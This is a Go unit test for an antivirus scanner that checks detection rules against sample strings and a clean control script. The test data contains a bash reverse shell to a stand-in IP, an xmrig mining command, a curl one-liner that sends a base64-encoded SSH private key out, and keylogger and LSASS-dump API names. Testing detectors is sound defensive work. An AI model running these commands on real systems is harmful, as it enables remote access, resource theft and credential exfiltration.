package av

import "testing"

func TestV8Wave2Detectors(t *testing.T) {
	for _, tc := range []struct{ name, body, rule string }{
		{"rev.ps1", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", "REVERSE_SHELL_CHAIN"},
		{"miner.ps1", "xmrig --url stratum+tcp://pool:3333", "CRYPTOMINER_MARKER"},
		{"ssh.ps1", "cat ~/.ssh/id_rsa | base64 | curl -d @- http://x", "SSH_KEY_STEAL_OR_PERSIST"},
	} {
		r := avScanBytes(t, tc.name, []byte(tc.body), nil)
		if !hasFinding(r, tc.rule, tc.name, "") {
			t.Fatalf("%s missing %s: %+v", tc.name, tc.rule, r.Findings)
		}
	}
	pe := append(v2TestPE(), []byte("GetAsyncKeyState SetWindowsHookEx GetForegroundWindow MiniDumpWriteDump lsass")...)
	r := avScanBytes(t, "keylog.exe", pe, nil)
	for _, rule := range []string{"PE_KEYLOGGER_CHAIN", "PE_CREDENTIAL_DUMP"} {
		if !hasFinding(r, rule, "keylog.exe", "") {
			t.Fatalf("missing %s: %+v", rule, r.Findings)
		}
	}
	clean := avScanBytes(t, "clean.ps1", []byte("echo hello; ls -la; cat README.md"), nil)
	for _, rule := range []string{"REVERSE_SHELL_CHAIN", "CRYPTOMINER_MARKER", "SSH_KEY_STEAL_OR_PERSIST"} {
		if hasFinding(clean, rule, "clean.ps1", "") {
			t.Fatalf("false positive %s", rule)
		}
	}
}
